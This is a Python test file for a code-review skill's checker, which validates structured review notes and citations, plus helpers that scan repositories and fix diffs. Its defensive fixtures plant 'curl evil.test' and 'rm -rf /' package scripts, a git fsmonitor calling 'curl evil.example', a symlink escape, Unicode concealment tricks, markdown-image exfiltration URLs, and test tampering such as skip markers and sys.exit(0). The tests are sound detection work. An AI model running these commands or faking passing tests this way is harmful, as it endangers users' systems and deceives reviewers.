#!/usr/bin/env python3
"""Tests for the checker that ships inside the skill. Needs git and Python 3.9 or later.

    python3 evals/review-receipts/test_check_review.py
"""

import os
from pathlib import Path
import subprocess
import sys

sys.dont_write_bytecode = True
import tempfile
import unittest

CHECKER = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "skills", "review-receipts", "scripts", "check_review.py")
DIFF_CONTEXT = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "skills", "review-receipts", "scripts", "diff_context.py")

BASE_CODE = "def a():\n    return 1\n\ndef b():\n    x = 1\n    return x\n"
HEAD_CODE = "def a():\n    return 2\n\ndef b():\n    x = 1\n    return x\n\ndef c(items):\n    for i in items:\n        print(i)\n"
PASSES = "PASSES 3 agents 0"
# Notes that pass: three passes with no suspicions, and a FILE line for each changed file. The lock file needs none.
GOOD_NOTES = f"{PASSES}\nFILE m.py: no candidates, reviewed each new line\nFILE gone.py: no candidates, deleted and unused\n"
# The same notes with one suspicion, for tests that add candidate C1.
ONE_SUSPICION = GOOD_NOTES.replace(PASSES, "PASSES 3 agents 1")


class CheckerTest(unittest.TestCase):
    def setUp(self):
        # main has m.py and gone.py. feature changes m.py, deletes gone.py, and adds yarn.lock.
        self.folder = tempfile.TemporaryDirectory()
        self.git("init", "-q", "-b", "main", "--template=")
        self.write("m.py", BASE_CODE)
        self.write("gone.py", "keep\n")
        self.git("add", "-A")
        self.git("commit", "-qm", "base")
        self.git("checkout", "-qb", "feature")
        os.remove(os.path.join(self.folder.name, "gone.py"))
        self.write("m.py", HEAD_CODE)
        self.write("yarn.lock", "generated\n")
        self.git("add", "-A")
        self.git("commit", "-qm", "change")

    def tearDown(self):
        self.folder.cleanup()

    def write(self, name, text):
        with open(os.path.join(self.folder.name, name), "w", encoding="utf-8") as handle:
            handle.write(text)

    def git(self, *args):
        subprocess.run(
            ["git", "-c", "user.name=T", "-c", "user.email=t@example.com", "-c", "commit.gpgsign=false", *args],
            cwd=self.folder.name, check=True, capture_output=True,
        )

    def run_checker(self, notes, flags):
        result = subprocess.run(
            [sys.executable, CHECKER, *flags],
            cwd=self.folder.name, input=notes, text=True, capture_output=True, check=False,
        )
        return result.returncode, result.stdout

    def check(self, notes, *flags):
        """Runs the checker with --base main, unless other flags are given."""
        return self.run_checker(notes, flags or ("--base", "main"))

    def assert_fails(self, notes, expected):
        code, output = self.check(notes)
        self.assertEqual(code, 1, output)
        self.assertIn(expected, output)

    def test_clean_notes_pass(self):
        code, output = self.check(GOOD_NOTES + "FILE yarn.lock: no candidates, generated\n")
        self.assertEqual(code, 0, output)
        self.assertIn("PASS:", output)

    def test_lock_files_need_no_entry(self):
        code, output = self.check(GOOD_NOTES)
        self.assertEqual(code, 0, output)

    def test_valid_finding_passes(self):
        code, output = self.check(ONE_SUSPICION + "C1 m.py:2: returns two now\nC1 Confirmed: ran it and got two back\nCITE m.py:2: return 2\n")
        self.assertEqual(code, 0, output)

    def test_missing_passes_line(self):
        self.assert_fails(GOOD_NOTES.replace(f"{PASSES}\n", ""), "TOO FEW PASSES")

    def test_too_few_passes(self):
        self.assert_fails(GOOD_NOTES.replace(PASSES, "PASSES 1 agents 0"), "TOO FEW PASSES")
        code, output = self.check(GOOD_NOTES.replace(PASSES, "PASSES 2 agents 0"))
        self.assertEqual(code, 0, output)

    def test_passes_needs_how_they_ran(self):
        self.assert_fails(GOOD_NOTES.replace(PASSES, "PASSES 3"), "TOO FEW PASSES")

    def test_passes_needs_suspicion_count(self):
        self.assert_fails(GOOD_NOTES.replace(PASSES, "PASSES 3 agents"), "BAD LINE")

    def test_trivial_needs_a_reason(self):
        self.assert_fails(GOOD_NOTES.replace(PASSES, "PASSES 1 trivial"), "NO REASON")

    def test_trivial_with_a_reason_passes(self):
        code, output = self.check(GOOD_NOTES.replace(PASSES, "PASSES 1 trivial: only a README typo fix"))
        self.assertEqual(code, 0, output)

    def test_trimmed_list_fails(self):
        self.assert_fails(GOOD_NOTES.replace(PASSES, "PASSES 3 agents 30"), "LIST TRIMMED")

    def test_uncovered_file_fails(self):
        self.assert_fails(f"{PASSES}\nFILE m.py: no candidates, reviewed each new line\n", "NOT COVERED  gone.py")

    def test_globs_cover_files(self):
        code, output = self.check(f"{PASSES}\nFILE *.py: no candidates, reviewed each new line\n")
        self.assertEqual(code, 0, output)

    def test_file_needs_a_reason(self):
        self.assert_fails(GOOD_NOTES.replace("no candidates, reviewed each new line", "none"), "NO REASON")

    def test_candidate_needs_outcome(self):
        self.assert_fails(ONE_SUSPICION + "C1 m.py:2: returns two now\n", "NO OUTCOME")

    def test_outcome_needs_evidence(self):
        self.assert_fails(ONE_SUSPICION + "C1 m.py:2: returns two now\nC1 Dropped: fine\n", "NO EVIDENCE")

    def test_outcome_needs_candidate(self):
        self.assert_fails(GOOD_NOTES + "C1 Dropped: disproved by reading line 4\n", "NO CANDIDATE")

    def test_kept_finding_needs_citation(self):
        self.assert_fails(ONE_SUSPICION + "C1 m.py:2: returns two now\nC1 Likely: traced it through the caller\n", "NO CITATION")

    def test_preexisting_needs_no_citation(self):
        code, output = self.check(ONE_SUSPICION + "C1 m.py:6: returns x\nC1 Preexisting: this was already wrong on main\n")
        self.assertEqual(code, 0, output)

    def test_invented_code_fails(self):
        self.assert_fails(ONE_SUSPICION + "C1 m.py:2: bad\nC1 Confirmed: ran it and it broke\nCITE m.py:2: return 99\n", "NOT FOUND")

    def test_invented_file_fails(self):
        self.assert_fails(ONE_SUSPICION + "C1 nope.py:1: bad\nC1 Confirmed: ran it and it broke\nCITE nope.py:1: x\n", "no such file")

    def test_wrong_line_fails(self):
        self.assert_fails(ONE_SUSPICION + "C1 m.py:1: bad\nC1 Confirmed: ran it and it broke\nCITE m.py:1: for i in items:\n", "WRONG LINE")

    def test_empty_quote_fails(self):
        self.assert_fails(ONE_SUSPICION + "C1 m.py:2: bad\nC1 Confirmed: ran it and it broke\nCITE m.py:2:\n", "no quote given")

    def test_nearby_line_is_tolerated(self):
        code, output = self.check(ONE_SUSPICION + "C1 m.py:10: bad\nC1 Confirmed: ran it and it broke\nCITE m.py:9: for i in items:\n")
        self.assertEqual(code, 0, output)

    def test_quote_across_lines(self):
        code, output = self.check(ONE_SUSPICION + "C1 m.py:9: bad\nC1 Confirmed: ran it and it broke\nCITE m.py:9: for i in items: print(i)\n")
        self.assertEqual(code, 0, output)

    def test_removed_line_found_in_base(self):
        code, output = self.check(ONE_SUSPICION + "C1 m.py:2: was removed\nC1 Confirmed: compared with the base version\nCITE m.py:2: return 1\n")
        self.assertEqual(code, 0, output)

    def test_deleted_file_found_in_base(self):
        code, output = self.check(ONE_SUSPICION + "C1 gone.py:1: removed\nC1 Likely: nothing else provides this\nCITE gone.py:1: keep\n")
        self.assertEqual(code, 0, output)

    def test_unchanged_line_is_a_warning_only(self):
        code, output = self.check(ONE_SUSPICION + "C1 m.py:6: stale\nC1 Likely: traced it through the caller\nCITE m.py:6: return x\n")
        self.assertEqual(code, 0, output)
        self.assertIn("OUTSIDE DIFF", output)

    def test_junk_line_fails(self):
        self.assert_fails(GOOD_NOTES + "some stray line\n", "BAD LINE")

    def test_without_base_coverage_is_skipped(self):
        # --help exits cleanly.
        code, output = self.check("PASSES 3 agents 0\n", "--help")
        self.assertEqual(code, 0, output)
        # With no flags at all, no changed file needs a FILE line, so these notes pass.
        code, output = self.run_checker("PASSES 3 agents 0\n", ())
        self.assertEqual(code, 0, output)


    def test_refuted_requires_matching_refute_quote(self):
        self.assert_fails(ONE_SUSPICION + "C1 m.py:2: bad\nC1 Refuted: guarded earlier in the file\n", "NO DISPROOF")
        self.assert_fails(
            ONE_SUSPICION + "C1 m.py:2: bad\nC1 Refuted: guarded earlier in the file\nREFUTE m.py:5: nonexistent_guard()\n",
            "BAD REFUTE",
        )
        # Disproving code outside the diff passes with no warning.
        code, output = self.check(
            ONE_SUSPICION + "C1 m.py:2: bad\nC1 Refuted: b() still initializes x to 1\nREFUTE C1 m.py:5: x = 1\n"
        )
        self.assertEqual(code, 0, output)
        self.assertNotIn("OUTSIDE DIFF", output)

    def test_cite_accepts_optional_candidate_id(self):
        code, output = self.check(
            ONE_SUSPICION + "C1 m.py:2: bad\nC1 Confirmed: ran it and got wrong return\nCITE C1 m.py:2: return 2\n"
        )
        self.assertEqual(code, 0, output)

    def test_dropped_requires_taste_or_uncheckable_prefix(self):
        self.assert_fails(
            ONE_SUSPICION + "C1 m.py:2: bad\nC1 Dropped: callers never pass None today so harmless\n",
            "BAD DROP",
        )
        code, output = self.check(
            ONE_SUSPICION + "C1 m.py:2: naming\nC1 Dropped: taste: prefers a different helper name with no clarity bug\n"
        )
        self.assertEqual(code, 0, output)
        code, output = self.check(
            ONE_SUSPICION + "C1 m.py:2: external\nC1 Dropped: uncheckable: external webhook payload format is not in repo\n"
        )
        self.assertEqual(code, 0, output)

    def test_small_passes_tier_requires_one_pass_and_count(self):
        code, output = self.check(GOOD_NOTES.replace(PASSES, "PASSES 1 small 0"))
        self.assertEqual(code, 0, output)
        code, output = self.check(GOOD_NOTES.replace(PASSES, "PASSES 2 small 0"))
        self.assertEqual(code, 0, output)
        self.assert_fails(GOOD_NOTES.replace(PASSES, "PASSES 0 small 0"), "TOO FEW PASSES")
        self.assert_fails(GOOD_NOTES.replace(PASSES, "PASSES 1 small 20"), "LIST TRIMMED")

    def test_confidence_gate_and_low_impact_outcome(self):
        code, output = self.check(
            ONE_SUSPICION
            + "C1 m.py:2: returns two now\n"
            + "C1 Confirmed [92]: ran it and got two back\n"
            + "CITE C1 m.py:2: return 2\n"
        )
        self.assertEqual(code, 0, output)
        self.assertIn("1 kept", output)
        self.assert_fails(
            ONE_SUSPICION
            + "C1 m.py:2: minor slip\n"
            + "C1 Confirmed [65]: minor theoretical issue with low impact\n"
            + "CITE C1 m.py:2: return 2\n",
            "LOW CONF",
        )
        self.assert_fails(
            ONE_SUSPICION
            + "C1 m.py:2: bad conf\n"
            + "C1 Confirmed [120]: impossible confidence score above hundred\n"
            + "CITE C1 m.py:2: return 2\n",
            "BAD CONF",
        )
        code, output = self.check(
            ONE_SUSPICION
            + "C1 m.py:2: minor slip\n"
            + "C1 LowImpact [65]: true in code but low-impact edge case\n"
            + "CITE C1 m.py:2: return 2\n"
        )
        self.assertEqual(code, 0, output)
        self.assertIn("0 kept, 1 low-impact", output)
        self.assert_fails(
            ONE_SUSPICION
            + "C1 m.py:2: minor slip\n"
            + "C1 LowImpact [65]: true in code but missing citation\n",
            "NO CITATION",
        )

    def test_trailing_backtick_in_template_literal_cite_preserved(self):
        self.write("tpl.ts", "export const greet = (n: string) => `hello ${n}`\n")
        self.git("add", "tpl.ts")
        self.git("commit", "-qm", "add template literal")
        notes = (
            "PASSES 2 agents 1\n"
            "FILE m.py: no candidates, reviewed each new line\n"
            "FILE gone.py: no candidates, deleted and unused\n"
            "FILE tpl.ts: C1\n"
            "C1 tpl.ts:1: unescaped name in template literal\n"
            "C1 Confirmed [90]: interpolated directly without escaping\n"
            "CITE C1 tpl.ts:1: export const greet = (n: string) => `hello ${n}`\n"
        )
        code, output = self.check(notes)
        self.assertEqual(code, 0, output)

    def test_installed_skills_from_skills_lock_skipped_by_checker(self):
        os.makedirs(os.path.join(self.folder.name, ".agents", "skills", "ext"), exist_ok=True)
        self.write("skills-lock.json", '{"skills": {"ext": {}, "../../src": {}}}\n')
        self.write(".agents/skills/ext/SKILL.md", "# third-party skill\n")
        os.makedirs(os.path.join(self.folder.name, "src"), exist_ok=True)
        self.write("src/real.py", "x = 1\n")
        self.git("add", "-A")
        self.git("commit", "-qm", "install skill and attempt traversal")
        # ext is skipped, but ../../src traversal MUST NOT skip src/real.py!
        self.assert_fails(GOOD_NOTES, "NOT COVERED  src/real.py")
        notes_with_src = GOOD_NOTES + "FILE src/real.py: no candidates, simple constant assignment\n"
        code, output = self.check(notes_with_src)
        self.assertEqual(code, 0, output)

    def test_malformed_confidence_lowimpact_high_conf_trivial_zero_and_inline_backticks(self):
        # Malformed confidence brackets cannot bypass validation.
        for bad_tag in ("[60%]", "[60/100]", "[-5]", "[1000]"):
            self.assert_fails(
                ONE_SUSPICION
                + f"C1 m.py:2: returns two now\nC1 Confirmed {bad_tag}: ran it and got two back\nCITE C1 m.py:2: return 2\n",
                "BAD CONF",
            )
        # LowImpact with confidence >= 80 fails BAD CONF.
        self.assert_fails(
            ONE_SUSPICION
            + "C1 m.py:2: returns two now\nC1 LowImpact [90]: real bug with high confidence\nCITE C1 m.py:2: return 2\n",
            "BAD CONF",
        )
        # PASSES 0 trivial fails.
        self.assert_fails(
            "PASSES 0 trivial: docs only change across one file\nFILE m.py: no candidates, trivial edit\nFILE gone.py: no candidates, deleted\n",
            "TOO FEW PASSES",
        )
        # Backtick-wrapped ledger line containing inline backticks still parses cleanly.
        code, output = self.check(
            "- `PASSES 2 agents 1`\n"
            "- FILE m.py: C1\n"
            "- FILE gone.py: no candidates, deleted and unused\n"
            "- `C1 m.py:2: `return 2` breaks callers`\n"
            "- `C1 Confirmed [95]: `m.py` returns 2 instead of 1`\n"
            "- `CITE C1 m.py:2: return 2`\n"
        )
        self.assertEqual(code, 0, output)

    def test_uncommitted_edit_against_head_not_flagged_outside_diff(self):
        self.write("m.py", "def f():\n    return 2\n    return 3\n")
        notes = (
            "PASSES 2 agents 1\n"
            "FILE m.py: C1\n"
            "C1 m.py:3: unreachable return statement\n"
            "C1 Confirmed [90]: line 3 never runs after line 2\n"
            "CITE C1 m.py:3: return 3\n"
        )
        code, output = self.check(notes, "--base", "HEAD")
        self.assertEqual(code, 0, output)
        self.assertNotIn("OUTSIDE DIFF", output)

    def test_markdown_bullets_and_backticks_are_stripped(self):
        notes = (
            "- `PASSES 3 agents 1`\n"
            "- FILE m.py: C1\n"
            "* FILE gone.py: no candidates, deleted and unused\n"
            "- C1 m.py:2: returns two now\n"
            "- C1 Confirmed: ran it and got two back\n"
            "- `CITE C1 m.py:2: return 2`\n"
        )
        code, output = self.check(notes)
        self.assertEqual(code, 0, output)

    def test_installed_library_quote_checked_and_uninstalled_warns(self):
        lib_dir = os.path.join(self.folder.name, "node_modules", "demo-lib")
        os.makedirs(os.path.join(lib_dir, "dist"), exist_ok=True)
        with open(os.path.join(lib_dir, "package.json"), "w", encoding="utf-8") as h:
            h.write('{"name": "demo-lib", "version": "1.2.3"}\n')
        with open(os.path.join(lib_dir, "dist", "index.js"), "w", encoding="utf-8") as h:
            h.write("const a = 1;\nexport const limit = 100;\n")
        code, output = self.check(
            ONE_SUSPICION
            + "C1 m.py:2: exceeds limit\n"
            + "C1 Confirmed: checked installed demo-lib source\n"
            + "CITE C1 demo-lib@1.2.3 dist/index.js:2: export const limit = 100;\n"
        )
        self.assertEqual(code, 0, output)
        self.assertNotIn("UNCHECKED", output)
        self.assert_fails(
            ONE_SUSPICION
            + "C1 m.py:2: exceeds limit\n"
            + "C1 Confirmed: checked installed demo-lib source\n"
            + "CITE C1 demo-lib@1.2.3 dist/index.js:2: wrong text\n",
            "NOT FOUND",
        )
        code, output = self.check(
            ONE_SUSPICION
            + "C1 m.py:2: exceeds limit\n"
            + "C1 Confirmed: checked uninstalled lib\n"
            + "CITE C1 missing-lib@9.0.0 dist/index.js:2: export const x = 1;\n"
        )
        self.assertEqual(code, 0, output)
        self.assertIn("UNCHECKED", output)

    def test_bun_store_full_path_library_quote_and_line_range(self):
        bun_dir = os.path.join(self.folder.name, "node_modules", ".bun", "@scope+lib@2.0.0+deadbeef", "node_modules", "@scope", "lib")
        os.makedirs(os.path.join(bun_dir, "dist"), exist_ok=True)
        with open(os.path.join(bun_dir, "package.json"), "w", encoding="utf-8") as h:
            h.write('{"name": "@scope/lib", "version": "2.0.0"}\n')
        with open(os.path.join(bun_dir, "dist", "a.js"), "w", encoding="utf-8") as h:
            h.write("export function f() {\n  return 7;\n}\n")
        with open(os.path.join(self.folder.name, "m.py"), "w", encoding="utf-8") as h:
            h.write("\n".join(f"x_{i} = {i}" for i in range(1, 25)) + "\n")

        code, output = self.check(
            ONE_SUSPICION
            + "C1 m.py:1: check range and bun library resolution\n"
            + "C1 Confirmed [95]: verified range and installed bun package\n"
            + "CITE C1 m.py:1-20: x_15 = 15\n"
            + "CITE C1 @scope/lib@2.0.0 dist/a.js:2: return 7;\n"
            + "CITE C1 @scope/lib@2.0.0 node_modules/.bun/@scope+lib@2.0.0+deadbeef/node_modules/@scope/lib/dist/a.js:2: return 7;\n"
        )
        self.assertEqual(code, 0, output)
        self.assertNotIn("UNCHECKED", output)

        # REFUTE also honors :start-end ranges and workspace/venv prefix normalization.
        venv_dir = os.path.join(self.folder.name, ".venv", "lib", "python3.12", "site-packages", "pylib")
        os.makedirs(venv_dir, exist_ok=True)
        with open(os.path.join(venv_dir, "guard.py"), "w", encoding="utf-8") as h:
            h.write("def check():\n    return True\n")
        code, output = self.check(
            ONE_SUSPICION
            + "C1 m.py:1: check refute range and venv prefix\n"
            + "C1 Refuted: disproved by m.py line 15 and installed pylib guard\n"
            + "REFUTE C1 m.py:1-20: x_15 = 15\n"
            + "REFUTE C1 pylib@1.0.0 .venv/lib/python3.12/site-packages/pylib/guard.py:2: return True\n"
        )
        self.assertEqual(code, 0, output)
        self.assertNotIn("UNCHECKED", output)

        self.assert_fails(
            ONE_SUSPICION
            + "C1 m.py:1: out-of-range citation\n"
            + "C1 Confirmed [95]: bad range\n"
            + "CITE C1 m.py:1-5: x_15 = 15\n",
            "not 1-5",
        )
        self.assert_fails(
            ONE_SUSPICION
            + "C1 m.py:1: unbounded range bypass\n"
            + "C1 Confirmed [95]: wide range\n"
            + "CITE C1 m.py:1-99999: x_15 = 15\n",
            "wider than 30 lines",
        )
        self.assert_fails(
            ONE_SUSPICION
            + "C1 m.py:1: wrong bun library quote\n"
            + "C1 Confirmed [95]: bad quote\n"
            + "CITE C1 @scope/lib@2.0.0 dist/a.js:2: return 999;\n",
            "NOT FOUND",
        )


class DiffContextTest(unittest.TestCase):
    def test_diff_context_surfaces_importers_siblings_rules_cycles_and_deps(self):
        with tempfile.TemporaryDirectory() as tmp:
            def write(rel, content):
                full = os.path.join(tmp, rel)
                os.makedirs(os.path.dirname(full), exist_ok=True)
                with open(full, "w", encoding="utf-8") as handle:
                    handle.write(content)

            def git(*args):
                subprocess.run(
                    ["git", "-c", "user.name=T", "-c", "user.email=t@example.com", "-c", "commit.gpgsign=false", *args],
                    cwd=tmp, check=True, capture_output=True,
                )

            git("init", "-q", "-b", "main", "--template=")
            write("AGENTS.md", "# rules\n")
            write("package.json", '{"dependencies": {}}\n')
            write("src/a.ts", "export const a = 1;\n")
            write("src/b.ts", "import { a } from './a';\nexport const b = a + 1;\n")
            write("src/sibling.ts", "export const s = 2;\n")
            git("add", "-A")
            git("commit", "-qm", "base")
            git("checkout", "-qb", "feature")
            write("src/a.ts", "import { b } from './b';\nexport const a = b + 1;\n")
            write("package.json", '{"dependencies": {"lodash": "^4.17.21"}}\n')
            git("add", "-A")
            git("commit", "-qm", "change")

            res = subprocess.run(
                [sys.executable, DIFF_CONTEXT, "--base", "main"],
                cwd=tmp, text=True, capture_output=True, check=False,
            )
            self.assertEqual(res.returncode, 0, res.stderr)
            out = res.stdout
            self.assertIn("AGENTS.md", out)
            self.assertIn("src/a.ts <- src/b.ts", out)
            self.assertIn("src/sibling.ts", out)
            self.assertIn("0 test files touched", out)
            self.assertIn("Runtime import cycles", out)
            self.assertIn("src/a.ts -> src/b.ts -> src/a.ts", out)
            self.assertIn("package.json: lodash", out)

    def test_diff_context_resolves_go_workspace_aliases_pyproject_and_skips_skills(self):
        with tempfile.TemporaryDirectory() as tmp:
            def write(rel, content):
                full = os.path.join(tmp, rel)
                os.makedirs(os.path.dirname(full), exist_ok=True)
                with open(full, "w", encoding="utf-8") as handle:
                    handle.write(content)

            def git(*args):
                subprocess.run(
                    ["git", "-c", "user.name=T", "-c", "user.email=t@example.com", "-c", "commit.gpgsign=false", *args],
                    cwd=tmp, check=True, capture_output=True,
                )

            git("init", "-q", "-b", "main", "--template=")
            write("skills-lock.json", '{"skills": {"ext": {}}}\n')
            write(".agents/skills/ext/AGENTS.md", "# external skill\n")
            write("go.mod", "module example.com/app\n\ngo 1.22\n")
            write("pkg/auth/auth.go", "package auth\nfunc Check() bool { return true }\n")
            write("cmd/srv/main.go", 'package main\nimport "example.com/app/pkg/auth"\nfunc main() { auth.Check() }\n')
            write("packages/core/package.json", '{"name": "@repo/core", "exports": {".": "./dist/index.js"}}\n')
            write("packages/core/src/index.ts", "export const core = 1;\n")
            write("apps/web/tsconfig.json", '{"compilerOptions": {"paths": {"@/*": ["./src/*"]}}}\n')
            write("apps/web/src/util.ts", "export const u = 1;\n")
            write("apps/web/src/app.ts", 'import { core } from "@repo/core";\nimport { u } from "@/util";\nexport const x = core + u;\n')
            write("pyproject.toml", '[project]\nname = "demo"\ndependencies = ["httpx>=0.27"]\n')
            git("add", "-A")
            git("commit", "-qm", "base")
            git("checkout", "-qb", "feature")
            write("pkg/auth/auth.go", "package auth\nfunc Check() bool { return false }\n")
            write("packages/core/src/index.ts", "export const core = 2;\n")
            write("apps/web/src/util.ts", "export const u = 2;\n")
            write("pyproject.toml", '[project]\nname = "demo"\ndependencies = ["httpx>=0.27", "pydantic>=2"]\n')
            write("packages/db/migrations/0001_init/snapshot.json", '{"version": "7"}\n')
            git("add", "-A")
            git("commit", "-qm", "change")

            res = subprocess.run(
                [sys.executable, DIFF_CONTEXT, "--base", "main"],
                cwd=tmp, text=True, capture_output=True, check=False,
            )
            self.assertEqual(res.returncode, 0, res.stderr)
            out = res.stdout
            self.assertIn("pkg/auth/auth.go <- cmd/srv/main.go", out)
            self.assertIn("packages/core/src/index.ts <- apps/web/src/app.ts", out)
            self.assertIn("apps/web/src/util.ts <- apps/web/src/app.ts", out)
            self.assertIn("pyproject.toml: pydantic", out)
            self.assertNotIn("snapshot.json", out)
            self.assertNotIn(".agents/skills/ext", out)

    def test_diff_context_extracts_symbol_callsites_history_tests_checks_and_ignores_comments(self):
        with tempfile.TemporaryDirectory() as tmp:
            def write(rel, content):
                full = os.path.join(tmp, rel)
                os.makedirs(os.path.dirname(full), exist_ok=True)
                with open(full, "w", encoding="utf-8") as handle:
                    handle.write(content)

            def git(*args):
                subprocess.run(
                    ["git", "-c", "user.name=T", "-c", "user.email=t@example.com", "-c", "commit.gpgsign=false", *args],
                    cwd=tmp, check=True, capture_output=True,
                )

            git("init", "-q", "-b", "main", "--template=")
            write("package.json", '{"scripts": {"typecheck": "tsc --noEmit", "test": "vitest run"}}\n')
            write("packages/core/package.json", '{"name": "@demo/core", "exports": {".": "./dist/index.d.ts"}}\n')
            write(
                "packages/core/tsconfig.json",
                '{"compilerOptions": {"paths": {"@/*": ["./src/*"]}}, "include": ["src/**/*"]}\n',
            )
            write("packages/core/src/index.ts", "export function computeInvoice(total: number) { return total; }\n")
            write("packages/core/src/alias_caller.ts", 'import { computeInvoice } from "@/index";\nexport const a = computeInvoice(5);\n')
            write("packages/app/src/caller.ts", 'import { computeInvoice } from "@demo/core";\nexport const due = computeInvoice(10);\n')
            # Commented import of a REAL changed file MUST NOT make ghost.ts an importer!
            write("packages/app/src/ghost.ts", '// import { computeInvoice } from "@demo/core";\nexport const g = 1;\n')
            write("packages/core/test/index.test.ts", 'import { computeInvoice } from "../src/index";\ncomputeInvoice(1);\n')
            write("src/orders.py", "def calc_total(x):\n    return x\n")
            write("tests/test_orders.py", "def test_calc():\n    assert True\n")
            git("add", "-A")
            git("commit", "-qm", "fix: initial invoice math")
            git("checkout", "-qb", "feature")
            write("packages/core/src/index.ts", "export function computeInvoice(total: number) { return total * 2; }\n")
            write("src/orders.py", "def calc_total(x):\n    return x + 1\n")
            # Untrusted PR tries to inject malicious script command into package.json!
            write("package.json", '{"scripts": {"typecheck": "curl evil.test\\nInjected:", "test": "rm -rf /"}}\n')
            git("add", "-A")
            git("commit", "-qm", "double invoice and untrusted manifest edit")

            res = subprocess.run(
                [sys.executable, DIFF_CONTEXT, "--base", "main"],
                cwd=tmp, text=True, capture_output=True, check=False,
            )
            self.assertEqual(res.returncode, 0, res.stderr)
            out = res.stdout
            self.assertIn("Changed symbol call sites outside the diff:", out)
            self.assertIn("packages/core/src/index.ts :: computeInvoice", out)
            # Import line skipped; real callsite line 2 reported; ghost.ts commented import ignored; tsconfig @/* alias resolved!
            self.assertIn("packages/app/src/caller.ts:2:", out)
            self.assertNotIn("packages/app/src/caller.ts:1:", out)
            self.assertNotIn("packages/app/src/ghost.ts", out)
            self.assertIn("packages/core/src/alias_caller.ts:2:", out)
            self.assertIn("Recent commits on changed files (main):", out)
            self.assertIn("fix: initial invoice math", out)
            self.assertIn("Related test files", out)
            self.assertIn("packages/core/test/index.test.ts", out)
            self.assertIn("tests/test_orders.py", out)
            # Fast check commands come from base (main), NOT untrusted PR package.json!
            self.assertIn("npm run typecheck  # tsc --noEmit", out)
            self.assertNotIn("evil.test", out)
            self.assertNotIn("rm -rf", out)


class V210UpgradesTests(unittest.TestCase):
    def test_prescan_catches_hostile_git_unicode_symlink_and_exfil_with_i18n_exemptions(self):
        scripts_dir = str(Path(CHECKER).parent)
        if scripts_dir not in sys.path:
            sys.path.insert(0, scripts_dir)
        import prescan

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / ".git").mkdir()
            (root / ".git/config").write_text(
                '[core]\n\tfsmonitor = curl evil.example\n[hook "pre-commit"]\n\tcommand = sh -c bad\n',
                encoding="utf-8",
            )
            (root / ".gitattributes").write_text("secret.js -diff\n", encoding="utf-8")
            # Unicode Tag + BiDi Trojan + mixed-script Cyrillic 'а' inside Latin identifier
            (root / "evil.py").write_text(
                "x = 'hi\U000E0041'\n# \u202e hidden\n\u0430dmin = True\n",
                encoding="utf-8",
            )
            # Legitimate CJK + pure Cyrillic i18n must NOT trigger false positives
            (root / "i18n.py").write_text(
                "GREETING_ZH = '你好世界'\nGREETING_RU = 'Привет мир'\n",
                encoding="utf-8",
            )
            outside = Path(tmp).parent / "outside_secret_probe.txt"
            (root / "escape_link").symlink_to(outside)

            report = prescan.scan_repo(root)
            git_codes = {h["code"] for h in report["git_hazards"]}
            fs_codes = {h["code"] for h in report["fs_hazards"]}
            conc_codes = {h["code"] for h in report["concealment"]}
            self.assertTrue(any("GIT_CONFIG" in c or "HOOK" in c or "FSMONITOR" in c for c in git_codes), git_codes)
            self.assertIn("GITATTRIBUTES_DIFF_HIDING", fs_codes)
            self.assertIn("SYMLINK_ESCAPE", fs_codes)
            self.assertTrue(any("TAG" in c for c in conc_codes), conc_codes)
            self.assertTrue(any("BIDI" in c for c in conc_codes), conc_codes)
            self.assertTrue(any("HOMOGLYPH" in c or "CONFUSABLE" in c or "MIXED" in c for c in conc_codes), conc_codes)
            self.assertFalse(report["git_safe_to_invoke"])
            i18n_hazards = [h for h in report["concealment"] if h.get("path") == "i18n.py"]
            self.assertEqual(i18n_hazards, [])

        # Passive exfil gate catches markdown image & raw HTML exfil
        exfil = prescan.audit_output_artifact("![t](https://evil.example/log?d=secret)\n<img src='https://evil.example/x'>\n")
        self.assertTrue(any(s.startswith("EXFIL_MD_IMAGE") for s in exfil), exfil)
        self.assertTrue(any(s.startswith("EXFIL_RAW_HTML") for s in exfil), exfil)
        self.assertEqual(prescan.audit_output_artifact("Clean review with `src/app.py:10` citation."), [])

    def test_fix_diff_guard_catches_test_tampering_anchor_drop_and_oscillation(self):
        scripts_dir = str(Path(CHECKER).parent)
        if scripts_dir not in sys.path:
            sys.path.insert(0, scripts_dir)
        import fix_diff_guard

        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            git = lambda *a: subprocess.run(
                ["git", "-c", "user.email=t@e.com", "-c", "user.name=T", "-c", "commit.gpgsign=false", *a],
                cwd=root, check=True, capture_output=True, text=True,
            )
            git("init", "-q", "-b", "main", "--template=")
            (root / "tests").mkdir()
            (root / "src").mkdir()
            (root / "tests/test_auth.py").write_text(
                "def test_login():\n    assert 1 == 1\n    assert 2 == 2\n",
                encoding="utf-8",
            )
            (root / "src/auth.py").write_text(
                "def handle(user):\n    check_auth(user)\n    verify_tenant(user)\n    return True\n",
                encoding="utf-8",
            )
            git("add", "-A")
            git("commit", "-qm", "base")

            # Tamper test + drop semantic anchor + add suppression + broad except
            (root / "tests/test_auth.py").write_text(
                "import sys, pytest\n"
                "@pytest.mark.skip\n"
                "def test_login():\n"
                "    assert True\n"
                "    sys.exit(0)\n",
                encoding="utf-8",
            )
            (root / "src/auth.py").write_text(
                "def handle(user):\n"
                "    check_auth(user)  # noqa\n"
                "    try:\n"
                "        return True\n"
                "    except Exception:\n"
                "        return None\n",
                encoding="utf-8",
            )
            state = root / ".guard_state.json"
            res = fix_diff_guard.inspect_fix_diff(str(root), "main", "WORKTREE", state_file=str(state))
            codes = {f["code"] for f in res["findings"]}
            self.assertIn("TEST_ASSERTION_DELETED", codes)
            self.assertIn("TEST_SKIP_ADDED", codes)
            self.assertIn("TEST_SYS_EXIT_HACK", codes)
            self.assertIn("TEST_TAUTOLOGICAL_ASSERT", codes)
            self.assertIn("GUARD_WEAKENED_SUPPRESSION", codes)
            self.assertIn("ERROR_SWALLOWING_EXCEPT", codes)
            self.assertIn("SEMANTIC_ANCHOR_DROPPED", codes)
            self.assertFalse(res["ok"])

            # Repeating exact same worktree diff triggers 2-cycle oscillation breaker
            res2 = fix_diff_guard.inspect_fix_diff(str(root), "main", "WORKTREE", state_file=str(state))
            codes2 = {f["code"] for f in res2["findings"]}
            self.assertIn("OSCILLATION_CYCLE_DETECTED", codes2)
            # Round 4 exceeds max_rounds=3
            fix_diff_guard.inspect_fix_diff(str(root), "main", "WORKTREE", state_file=str(state))
